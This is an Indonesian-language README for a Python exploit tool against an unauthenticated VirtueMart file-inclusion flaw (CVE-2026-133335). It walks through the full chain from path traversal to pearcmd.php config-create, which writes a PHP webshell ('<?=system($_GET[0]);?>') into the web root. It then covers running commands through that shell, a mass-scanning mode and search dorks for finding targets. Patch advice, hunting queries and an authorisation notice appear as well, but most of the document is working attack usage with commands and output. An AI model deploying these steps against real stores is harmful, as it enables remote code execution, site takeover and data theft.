# vm_lfi.py — CVE-2026-133335 (VirtueMart ≤ 4.8.7 LFI → RCE)

Tool uji dan eksploitasi untuk **CVE-2026-133335**: unauthenticated local file inclusion di
komponen Joomla `com_virtuemart`, lewat fallback nama controller yang tidak difilter, berujung
remote code execution bila server punya `pearcmd.php`.

Satu file Python, **stdlib saja**, tidak butuh `requests`, tidak butuh browser.

---

## 1. Ringkasan CVE

| Field | Nilai |
|---|---|
| CVE | CVE-2026-133335 |
| CNA | Joomla (`security@joomla.org`) |
| Publikasi | 2026-11-25 |
| CVSS 4.0 | **9.2 Critical** — `AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N/E:A` |
| CWE | CWE-98 — Improper Control of Filename for Include/Require |
| Terdampak | VirtueMart **4.0.0 – 4.8.7** |
| Diperbaiki | **4.8.8** (vendor menyarankan 4.8.10 karena ada dua CVE lain) |
| Status | `E:A` — dilaporkan sudah dieksploitasi di lapangan menurut record CNA |
| Autentikasi | Tidak perlu (unauthenticated) |

`AT:P` (Attack Requirements: Present) adalah bagian penting: kerentanan inklusinya selalu ada, tapi
ujung RCE-nya bergantung konfigurasi server. Tool ini memisahkan dua fakta itu dan tidak
mencampuradukkannya.

### CVE tetangga — bukan target tool ini

Dirilis bersamaan, plugin berbeda, jangan dicampur:

| CVE | Skor | Isu | Perbaikan |
|---|---|---|---|
| CVE-2026-133333 | 8.2 | PayPal Checkout — order jadi "paid" tanpa pembayaran | 4.8.10 |
| CVE-2026-133334 | 8.2 | iStraxx Download Simple — satu link valid menarik file berbayar lain | 4.8.2 |

---

## 2. Cara kerja

### 2.1 Root cause

`components/com_virtuemart/virtuemart.php`:

```php
$_controller = vRequest::getCmd('view', 0);              // 'view' dibaca lebih dulu
$task        = vRequest::getCmd('task','') ;
$vmFE        = vRequest::getInt('vmFE',0);
$managing    = $vmFE ? 0 : vmAccess::isManagingFE($_controller);
$basePath    = VMPATH_SITE;
if (empty($_controller)) {
    $_controller = vRequest::getCmd('controller', 'category');   // fallback, tanpa filter nama
}
$_class = 'VirtueMartController'.ucfirst($_controller);
if (file_exists($basePath.'/controllers/'.$_controller.'.php')) {
    require ($basePath.'/controllers/'.$_controller.'.php');     // SINK
}
```

`vRequest::getCmd()` cuma menjalankan:

```php
filter_var($v, FILTER_SANITIZE_SPECIAL_CHARS, FILTER_FLAG_STRIP_LOW|FILTER_FLAG_STRIP_HIGH)
  -> trim -> vmSpecialChars(strip_tags(vmSpecialChars_decode($str)))
```

Diuji dengan class asli di PHP 8.3: `../../../../tmp/x` keluar **utuh**. Jadi nama controller bisa
keluar dari direktori `controllers/` dan `require` memuat file PHP sembarang.

### 2.2 Bentuk patch (4.8.8+)

```php
public static function filterCmd(mixed $name): string|false {
    if ($name === null || $name === false || $name === '') return '';
    if (!is_string($name) || !preg_match('/^[A-Za-z0-9_]{1,25}$/', $name)) return false;
    return $name;
}
// virtuemart.php
$_controller = vRequest::filterCmd(vRequest::getCmd('view', ''));
if ($_controller === false) { return false; }
```

Whitelist 25 karakter alfanumerik. Titik dan slash mati.

### 2.3 Tiga batasan yang menentukan strategi

Ini yang membedakan CVE ini dari LFI buku teks, dan semuanya sudah diverifikasi di lab:

| Batasan | Konsekuensi |
|---|---|
| Sink menempelkan `.php` literal | hanya file yang **sudah** bernama `*.php` yang bisa di-include |
| `file_exists()` menjaga sink | `php://filter`, `data://`, wrapper lain, log poisoning, `/proc/self/environ` — **semua mati**. Jangan buang request ke sana |
| Fallback `handle_404` mencetak fatal di setiap miss | string `Fatal error` di body **bukan** bukti hit. Ini jebakan utama |

### 2.4 Gadget RCE: `pearcmd.php`

`pearcmd.php` (bagian dari PEAR, hampir selalu ada di PHP distro, cPanel `ea-php*`, Plesk
`/opt/plesk/php/*`) membaca ulang `$argv` dari query string mentah, dipecah pada `+`:

```
pear config-create <root> <file>
```

`<root>` di-serialize ke file yang ditulis. Karena PHP web mode memperlakukan apapun di luar
`<? ?>` sebagai output inline, `<?=system($_GET[0])?>` yang ditanam di `<root>` **dieksekusi**
begitu file di-fetch.

### 2.5 Alur lengkap

```
1. fingerprint komponen      components/com_virtuemart/virtuemart.php
2. baca versi (hint)         administrator/components/com_virtuemart/virtuemart.xml
3. kalibrasi oracle          controller acak -> "No File available"?
4. bukti traversal           ../ ×N ke helpers/config -> "Cannot declare class VmConfig"
5. cek patch                 nama traversal -> body kosong 200  =>  host sudah 4.8.8+
6. cari pearcmd              /usr/share/php, /opt/cpanel/*, /opt/plesk/*, dst
7. config-create             tulis shell ke docroot (absolute path)
8. konfirmasi file ada       lewat oracle, bukan asumsi
9. fetch + canary            echo <rand>$(id -un)  -> uid harus muncul
10. cleanup                  rm/find, verifikasi 404
```

---

## 3. Kebutuhan

| Kebutuhan | Keterangan |
|---|---|
| Python | **3.9+** (memakai `str.removeprefix`-style modern syntax, type hint `X | False`) |
| Modul | **stdlib saja** — `urllib`, `ssl`, `json`, `re`, `hashlib`, `argparse`, `concurrent.futures` |
| Jaringan | akses HTTP/HTTPS ke target |
| Opsional | proxy (`--proxy`), CSS/JS tidak diperlukan |
| Untuk eksploitasi | `register_argc_argv = On` di PHP target + `pearcmd.php` terjangkau + direktori web yang writable |
| Tidak perlu | `requests`, browser, headless Chrome, database |

Cek cepat:

```bash
python3 -V          # harus 3.9 atau lebih baru
python3 vm_lfi.py --help
```

---

## 4. Instalasi

Tidak ada instalasi. Satu file:

```bash
chmod +x vm_lfi.py
./vm_lfi.py --help
```

Kalau mau bisa dipanggil dari mana saja:

```bash
sudo install -m 0755 vm_lfi.py /usr/local/bin/vm_lfi
```

---

## 5. Penggunaan

### 5.1 Subcommand

```
vm_lfi.py {check,exploit,exists,cmd,clean,scan}
```

| Command | Fungsi | Menulis ke target? |
|---|---|---|
| `check` | Fingerprint, versi, oracle, bukti traversal, docroot, (opsional) cari pearcmd | **tidak** |
| `exists` | Oracle keberadaan file `.php` absolut di target | tidak |
| `exploit` | Chain penuh: LFI → config-create → shell → verifikasi RCE | **ya** |
| `cmd` | Jalankan perintah lewat shell yang sudah ada | ya (perintahmu) |
| `clean` | Hapus shell yang ditulis, verifikasi 404 | ya (hapus) |
| `scan` | Triage massal dari daftar URL | tidak |

### 5.2 Opsi global (sebelum subcommand)

```
--insecure, -k      lewati verifikasi TLS
--proxy URL         http://host:port
--timeout N         detik per request (default 20)
--delay N           jeda dasar antar request, diberi jitter (default 0)
--retries N         percobaan ulang untuk error yang mungkin pulih (default 2)
--threads N         paralelisme untuk pencarian pearcmd (default 6)
--verbose, -v       cetak setiap URL yang ditembak
```

Contoh aman untuk target produksi:

```bash
python3 vm_lfi.py --delay 1 --retries 1 --threads 3 check --url https://toko.example.com
```

### 5.3 `check` — selalu mulai dari sini

```bash
python3 vm_lfi.py check --url https://toko.example.com --find-pear
```

Tidak menulis apa pun. Output:

```
[*] target https://toko.example.com
[+] com_virtuemart present: True (200 47b)
[*] version: 4.0.20  [/administrator/components/com_virtuemart/virtuemart.xml -> 4.0.20]
[-] verdict: vulnerable — 4.0.20 is inside 4.0.0-4.8.7
[+] existence oracle: marker (vmError marker visible)
[+] traversal confirmed: 3x '../' reaches the Joomla root
[*]   evidence: Cannot declare class VmConfig, because the name is already in use in
[*] docroot from error leak: /var/www/html
[+] pearcmd present: /usr/share/php/pearcmd.php
{
  "target": "...", "component_present": true, "version": "4.0.20",
  "verdict": "vulnerable", "oracle": "marker",
  "docroot_depth": 3, "docroot": "/var/www/html"
}
```

Blok JSON terakhir dirancang untuk dipipe ke `jq` — **wajib** pakai `--json`, karena mode biasa
menulis log ke stdout dan `jq` akan gagal parse:

```bash
python3 vm_lfi.py check --url https://toko.example.com --json 2>/dev/null | jq -r '.verdict'
```

Exit code `check`: `0` LFI terbukti, `6` host patched, `3` tidak konklusif,
`2` bukan VirtueMart.

### 5.4 `exists` — oracle file

```bash
python3 vm_lfi.py exists --url https://toko.example.com \
    /usr/share/php/pearcmd \
    /var/www/html/configuration \
    /etc/passwd2
```

```
EXISTS  /usr/share/php/pearcmd.php        (200, 0b)
absent  /var/www/html/configuration.php   (200, 1129b)
absent  /etc/passwd2.php                  (200, 1099b)
```

Kolom ukuran, bukan status code, yang jadi pembeda: file yang **ada** tapi tidak mencetak apa pun
(seperti `pearcmd.php` yang hanya mendefinisikan fungsi) tampil `200` dengan `0b`, sementara yang
**tidak ada** mengembalikan halaman miss lengkap dengan `No File available`. Keduanya `200` di
sebagian besar host — jangan menyimpulkan dari status saja.

Path ditulis **tanpa** `.php` — sink menempelkannya sendiri.

### 5.5 `exploit` — chain penuh

```bash
python3 vm_lfi.py exploit --url https://toko.example.com \
    --webroot /var/www/html \
    --pearcmd /usr/share/php/pearcmd \
    --shell-name cache.php
```

```
[*] target https://toko.example.com
[*] oracle: marker (vmError marker visible)
[+] LFI confirmed at depth 3
[*] docroot: /var/www/html
[*] pearcmd forced: /usr/share/php/pearcmd.php
[*] config-create -> /var/www/html/cache.php
[+]   file present on disk
[+] RCE confirmed: https://toko.example.com/cache.php

--- remote id ---
uid=33(www-data) gid=33(www-data) groups=33(www-data)

shell: https://toko.example.com/cache.php?0=<command>
cleanup: ./vm_lfi.py clean --url https://toko.example.com --shell https://toko.example.com/cache.php
```

Opsi:

```
--webroot PATH       docroot absolut; kalau kosong, tool menebak dari leak error + daftar umum
--pearcmd PATH       paksa path pearcmd (tanpa .php); kalau kosong, tool mencari sendiri
--shell-name NAME    nama file output (default: acak 8 huruf, mis. vmqxzkrt.php)
--payload PHP        payload default `<?=system($_GET[0]);?>`
--force              lanjut walau canary traversal senyap
```

### 5.6 `cmd` — pakai shell yang sudah ada

```bash
python3 vm_lfi.py cmd --url https://toko.example.com \
    --shell https://toko.example.com/cache.php \
    --cmd 'id; uname -a'
```

### 5.7 `clean` — hapus dan verifikasi

```bash
python3 vm_lfi.py clean --url https://toko.example.com \
    --shell https://toko.example.com/cache.php \
    --path /var/www/html/cache.php     # opsional, lebih cepat & pasti
```

```bash
[+] shell removed via `find . -maxdepth 4 -name cache.php -delete` — verified 404/clean
```

Gerbangnya adalah **eksekusi**, bukan isi file: shell yang hidup mengembalikan output perintah,
jadi teks sumber (`#PEAR_Config`) tidak pernah muncul di respons. Cek berbasis string sumber hanya
cocok untuk serve statis — yaitu kasus di mana shell sudah mati. Sebelum menghapus, `clean` mengirim
canary aritmetika; kalau tidak ada hasil terkomputasi, perintah dianggap tidak ada dan `rm` tidak
dijalankan (idempoten, aman dijalankan dua kali).

### 5.8 `scan` — triage massal

```bash
python3 vm_lfi.py scan --file targets.txt
```

`targets.txt`: satu URL per baris, `#` untuk komentar.

```
https://a.example.com          vm=4.0.20   vulnerable lfi=yes
https://b.example.com          vm=4.8.10   patched    lfi=closed
https://c.example.com          no-virtuemart
```

Read-only — tidak ada tulisan ke target.

---

## 6. Output dan exit code

### 6.1 Format

- Baris ber-tag: `[*]` info, `[+]` sukses, `[!]` peringatan, `[-]` temuan/negatif
- `check` dan `scan` mengakhiri dengan ringkasan (JSON untuk `check`, tabel untuk `scan`)
- Semua evidence berupa angka yang bisa diukur ulang (`status`, `byte`), bukan narasi

### 6.2 Exit code

| Code | Arti | Tindakan |
|---|---|---|
| `0` | Selesai, sesuai harapan | — |
| `2` | Komponen `com_virtuemart` tidak terdeteksi | bukan target yang tepat |
| `3` | Oracle tak bisa membedakan include/non-include, **atau** canary traversal senyap | pakai `--force` hanya kalau yakin |
| `4` | `pearcmd.php` tidak ditemukan | LFI nyata, tapi tanpa gadget; coba `--pearcmd` |
| `5` | Chain tidak lengkap — file tidak tertulis atau tidak terjangkau | cek `register_argc_argv` / permission direktori |
| `6` | **Host sudah patched** (`filterCmd` aktif) | berhenti; jangan laporkan vulnerable |

Exit code dirancang untuk otomasi: `6` berarti aman, `0` pada `exploit` berarti shell hidup.

Kontrak yang sama berlaku untuk `check` (read-only): `0` = LFI terbukti (traversal canary menyala),
`6` = patched, `3` = tidak konklusif (oracle mati / traversal senyap), `2` = bukan VirtueMart.
`scan` mengembalikan `1` hanya kalau tidak ada satu pun target yang menjawab sebagai VirtueMart —
daftar host mati tidak boleh terbaca sebagai hasil bersih.

Catatan urutan yang mudah salah dibaca: kalau `pearcmd` tidak ketemu, yang keluar **`4`**, bukan `5`.
`5` hanya muncul setelah pearcmd ditemukan tapi penulisan/pengambilan file gagal. Kalau pakai
`--pearcmd` dengan path yang salah, hasilnya juga `5` (bukan `4`) — tool menganggap gadget "diberikan
operator" lalu gagal di tahap tulis.

---

## 7. Disiplin bukti

Tool ini tidak akan mengklaim sesuatu yang tidak bisa direproduksi.

- **Tidak menembak buta.** Tanpa bukti LFI → exit 3. Tanpa pearcmd → exit 4. `filterCmd` aktif → exit 6.
- **RCE hanya diklaim lewat canary terkomputasi.** Canary berbentuk `echo vm<rand>$((a+b))`: satu-
  satunya cara `<rand><hasil>` muncul adalah kalau server benar-benar mengevaluasi shell. Halaman
  yang merefleksikan URL (404 kustom, blok WAF, halaman pencarian) hanya mengembalikan `$((a+b))`
  mentah dan **tidak** lolos — dulu lolos, sekarang tidak.
- **Oracle yang tidak bisa membedakan apa pun mengembalikan UNKNOWN, bukan `absent`.** `exists` dan
  `find_pearcmd` menolak menyimpulkan saat `calibrate()` melaporkan oracle `broken`; satu probe yang
  hasilnya beda hanya karena jitter (nonce/timestamp) dikonfirmasi ulang sekali sebelum dianggap hit.
- **File tertulis ≠ shell.** File dikonfirmasi ada dulu (lewat oracle), lalu di-fetch, lalu canary
  wajib muncul.
- **Versi hanya petunjuk, perilaku adalah putusan.** Manifest bisa diproteksi; saat itu terjadi tool
  jatuh ke klasifikasi murni perilaku.

### Jebakan yang sudah dibayar (jangan diulang)

1. Regex yang mencocokkan `Fatal error` polos akan cocok dengan halaman miss dan menghasilkan
   "confirmed" palsu di host patched. Cocokkan nama class-nya saja.
2. `display_errors=0` menyembunyikan sinyal `Cannot declare class` sepenuhnya. Sinyal cadangan:
   satu depth mengembalikan body kosong sementara depth tetangga masih mencetak halaman miss.
3. Hitungan `../` harus mendarat tepat di `/` (segmen docroot + 3). Kurang satu level, hasilnya
   terbaca "file tidak ada" — false negative yang meyakinkan.
4. Payload harus **mentah**, bukan percent-encoded. Parsing argv butuh `<?` dan `+` literal.
5. `config-create` menulis relatif ke CWD worker PHP, **bukan** docroot. Selalu kirim path absolut.
6. `register_argc_argv=Off` hanya mematikan ujung RCE. LFI tetap nyata dan tetap layak dilaporkan —
   tool menulis "not written", bukan menebak.
7. Payload-nya perintah shell, bukan kode PHP. Cleanup pakai `rm`/`find`, **jangan**
   `unlink(__FILE__)`.
8. Port tertutup / DNS gagal tidak di-retry lagi (dulu `scan` menggantung 180 detik untuk satu host
   mati; sekarang tiga host — termasuk satu port mati — selesai dalam **0,25 detik**).
9. `--webroot` wajib ikut mengisi `docroot` internal; kalau tidak, prefix traversal jatuh ke hitungan
   default dan `file_exists()` selalu meleset — hasilnya "not written" yang menyesatkan pada host
   yang sebenarnya rentan. Bug ini ketangkap saat README ini divalidasi, bukan saat lab awal.

10. **Canary `$(id -un)` bukan bukti eksekusi.** Halaman yang merefleksikan URL memuat string canary
    apa adanya, jadi uji lama menyatakan "RCE confirmed" tanpa satu baris pun dieksekusi. Sekarang
    canary berbentuk aritmetika (`$((a+b))`) dan hasil hitungnya yang dicocokkan.
11. **`clean` tidak bisa memakai `#PEAR_Config` sebagai gerbang.** Shell yang hidup mengembalikan
    output perintah, jadi teks sumbernya tidak pernah ada di respons — gerbang itu hanya cocok untuk
    serve statis, artinya `clean` menolak membersihkan shell yang justru hidup. Gerbangnya sekarang
    eksekusi (canary), dan `rm` hanya dikirim kalau canary terbukti jalan.
12. **Oracle `broken` dulu tetap menjawab.** `exists()` mengembalikan `True` di host yang hanya punya
    404 generik, karena panjang body beda-beda antar request. Sekarang hasilnya `None` (UNKNOWN) dan
    `find_pearcmd` berhenti, bukan melaporkan "pearcmd present" dari halaman yang tidak pernah
    meng-include apa pun.
13. **Target list adalah input yang kotor.** `result.txt` di repo ini UTF-16LE (hasil `>` PowerShell):
    dulu `UnicodeDecodeError`. File CSV/ekspor lain membawa BOM UTF-8, baris hasil run sebelumnya
    membawa kolom tambahan (`https://h  no-virtuemart`). Sekarang dideteksi, di-strip, dedupe, dan
    baris tak terbaca dilewati dengan peringatan — bukan diam-diam hilang.

---

## 8. Batasan yang belum terbukti

Dokumen ini jujur soal apa yang **tidak** diverifikasi:

- **Belum ada host pihak ketiga yang disentuh.** Semua hasil berasal dari lab lokal: build VirtueMart
  asli (4.0.20 dan 4.8.10) dengan `virtuemart.php` + `vrequest.php` vendor dimuat bersama stub
  Joomla, disajikan PHP 8.3 statis.
- **`register_argc_argv=Off`**: LFI tetap terbukti, RCE tidak. Tool melaporkan apa adanya.
- **Gadget alternatif belum diburu.** Selain `pearcmd.php`/`peclcmd.php` ada kandidat lain
  (binary `vendor/bin` yang membaca query string), belum diverifikasi.
- **Klaim `E:A`** (exploited in the wild) murni dari record CNA. Per hari publikasi, advisory vendor
  dan CISA KEV tidak mengonfirmasi; ini dicatat sebagai klaim pihak ketiga, bukan temuan lapangan.

---

## 9. Deteksi dan perbaikan

### Perbaikan

Upgrade ke **4.8.8 atau lebih baru**. Vendor menyarankan **4.8.10** karena dua CVE tetangga.
Tersedia hotfix terpisah untuk yang tidak bisa langsung upgrade
(`HOTFIX_com_virtuemart_patcher_4.8.10.zip`).

### Hunt — log akses

Request `option=com_virtuemart` dengan `controller` atau `view` mengandung `../`:

```
GET /index.php?option=com_virtuemart&controller=..%2F..%2F..%2Fusr%2Fshare%2Fphp%2Fpearcmd&+config-create+...
```

### Hunt — filesystem

File `.php` tak dikenal di root Joomla, `tmp/`, `cache/`, `images/`, `media/` yang **diawali**
`#PEAR_Config 0.9` — itu sidik jari `config-create`, dan isinya memuat string penyerang yang
dikirim sebagai `<root>`.

```bash
grep -rl --include='*.php' '^#PEAR_Config' /var/www/html 2>/dev/null
```

---

## 10. Struktur file

```
cve-2026-133335/
├── vm_lfi.py      tool (stdlib only)
├── README.md      dokumen ini
├── tests/         regression suite, fixture lokal (tanpa target nyata)
│   ├── fake_vm.py      host VirtueMart palsu: banner, manifest, 404 generik, shell hidup
│   └── regression.sh   8 cek: JSON, exit code, UTF-16/BOM, refleksi vs RCE, clean, oracle
└── REPORT.md      laporan analisis: root cause, matriks lab, bukti
```

Jalankan suite kapan pun setelah mengubah tool:

```bash
bash tests/regression.sh        # 8 passed, 0 failed -> exit 0
```

Lab (tidak termasuk dalam repo, ada di cache scratch):

```
~/.hermes/cache/scratch/vm/
├── x/                      VirtueMart 4.0.20 (rentan)
├── y/z/                    VirtueMart 4.8.10 (patched)
├── hf/                     hotfix 4.8.10 (diff patchnya)
└── lab/                    harness + docroot + phpinc (PEAR lengkap)
```

---

## 11. Etika dan cakupan

Tool ini menulis file dan mengeksekusi perintah di target. Pakai hanya pada sistem yang kamu miliki
atau punya izin tertulis untuk diuji. `check` dan `scan` bersifat read-only dan aman untuk triage;
`exploit`, `cmd`, dan `clean` mengubah state.

Kalau menemukan host rentan milik pihak lain: jangan diambil alih. Laporkan ke pemilik atau
program disclosure yang berlaku, sertakan bukti minimal yang cukup (status code + ukuran body),
dan jangan menyertakan isi data pengguna.

---

## 12. Dorking 

body="com_virtuemart" && body="Joomla"
body="index.php?option=com_virtuemart&view=cart"

*CVE-2026-133335 · VirtueMart ≤ 4.8.7 · CWE-98 · CVSS 4.0 9.2*
